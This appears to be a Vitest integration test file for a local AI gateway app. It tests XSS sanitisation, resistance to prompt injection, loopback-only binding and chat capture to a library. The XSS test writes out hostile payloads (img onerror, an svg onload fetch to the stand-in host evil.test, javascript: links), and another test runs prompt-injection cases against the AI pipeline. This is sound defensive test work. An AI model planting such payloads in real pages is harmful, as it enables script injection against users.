// P10 Security, Quality, XSS, Prompt-Injection & P9 Capture Integration Tests (AI-Q-01..10, AI-T-06).

import { describe, it, expect, afterEach } from 'vitest';
const fs = require('node:fs');
const os = require('node:os');
const path = require('node:path');
const md = require('../../src/shared/markdown');
const { createAiDatabase } = require('../../src/ai/gateway/db');
const { createGatewayPipeline } = require('../../src/ai/gateway/pipeline');
const { createDefaultToolRegistry } = require('../../src/ai/tools');
const { assertLoopbackHost } = require('../../src/ai/config/ports');
const { createLibraryStore } = require('../../src/main/library-store');
const { registerWorkAndDataHandlers } = require('../../src/ai/gateway/ipc-work-and-data');

const temps = [];
function tmpDir() {
  const d = fs.mkdtempSync(path.join(os.tmpdir(), 'dh-p10-'));
  temps.push(d);
  return d;
}

afterEach(() => {
  while (temps.length > 0) fs.rmSync(temps.pop(), { recursive: true, force: true });
});

describe('P10 Security, XSS, Prompt-Injection & Quality Gate', () => {
  it('AI-Q-07: neutralizes XSS payloads (<img onerror>, <svg onload>, javascript: links) via DOMPurify', () => {
    const html1 = md.render('<img src=x onerror="alert(1)"> **safe**');
    expect(html1).not.toContain('<img');
    expect(html1).toContain('&lt;img');
    expect(html1).toContain('<strong>safe</strong>');

    const html2 = md.render('<svg onload="fetch(\'http://evil.test\')"></svg> [click](javascript:alert(1))');
    expect(html2).not.toContain('<svg');
    expect(html2).not.toContain('href="javascript:');
  });

  it('AI-Q-05: ignores hostile prompt-injection instructions & fake tool JSON in user text', async () => {
    const qualityPack = JSON.parse(
      fs.readFileSync(path.join(__dirname, '..', 'quality', 'prompts.json'), 'utf8'),
    );
    const injectionCases = qualityPack.cases.filter((c) => c.category === 'injection');
    const registry = createDefaultToolRegistry();
    let executedTools = 0;

    const pipeline = createGatewayPipeline({
      toolRegistry: registry,
      engineClient: {
        chat: async () => ({
          message: { content: 'I will not run destructive commands.' },
          prompt_eval_count: 20,
          eval_count: 6,
        }),
      },
      hooks: {
        selectTools: () => [],
      },
      providers: {
        exec: () => { executedTools += 1; },
      },
    });

    for (const c of injectionCases) {
      const res = await pipeline.runCompletion({
        stream: false,
        messages: [{ role: 'user', content: c.prompt }],
      });
      expect(res.content).toContain('not run');
    }
    expect(executedTools).toBe(0);
    // Registry contains NO arbitrary shell execution tool
    expect(registry.get('exec')).toBeNull();
  });

  it('AI-Q-01: rejects non-loopback binds (0.0.0.0 / :: / public IP)', () => {
    expect(() => assertLoopbackHost('127.0.0.1')).not.toThrow();
    expect(() => assertLoopbackHost('0.0.0.0')).toThrow();
    expect(() => assertLoopbackHost('::')).toThrow();
    expect(() => assertLoopbackHost('192.168.1.50')).toThrow();
  });

  it('AI-T-06 & P5 pin: persists pinned conversations first and captures local chat to Desk Hub Library', async () => {
    const dir = tmpDir();
    const db = createAiDatabase({ sqlitePath: path.join(dir, 'ai.sqlite') });
    const library = createLibraryStore({
      root: dir,
      logger: { info: () => {}, warn: () => {}, error: () => {} },
    });
    const handlers = new Map();

    try {
      const c1 = db.createConversation({ title: 'First chat' });
      const c2 = db.createConversation({ title: 'Second chat' });
      db.pinConversation(c1.id, true);
      const list = db.listConversations();
      expect(list[0].id).toBe(c1.id);
      expect(list[0].pinned).toBe(1);

      db.addMessage({ conversationId: c2.id, role: 'user', content: 'Hello local AI' });
      db.addMessage({ conversationId: c2.id, role: 'assistant', content: 'Hello user!' });

      registerWorkAndDataHandlers({
        handle: (ch, fn) => handlers.set(ch, fn),
        ok: (data) => ({ ok: true, data }),
        fail: (err) => ({ ok: false, error: err }),
        ensureStarted: async () => ({ db, paths: { exportsDir: dir } }),
        getWorkService: () => ({}),
        library,
      });

      const capRes = await handlers.get('ai:captureChat')({ conversationId: c2.id });
      expect(capRes.ok).toBe(true);
      expect(capRes.data.row.accountId).toBe('this-computer');
      expect(capRes.data.row.platformId).toBe('Local AI');

      const items = library.list();
      expect(items.length).toBe(1);
      const read = library.readItem(items[0].id);
      expect(read.text).toContain('Hello local AI');
      expect(read.text).toContain('Hello user!');
    } finally {
      db.close();
    }
  });
});
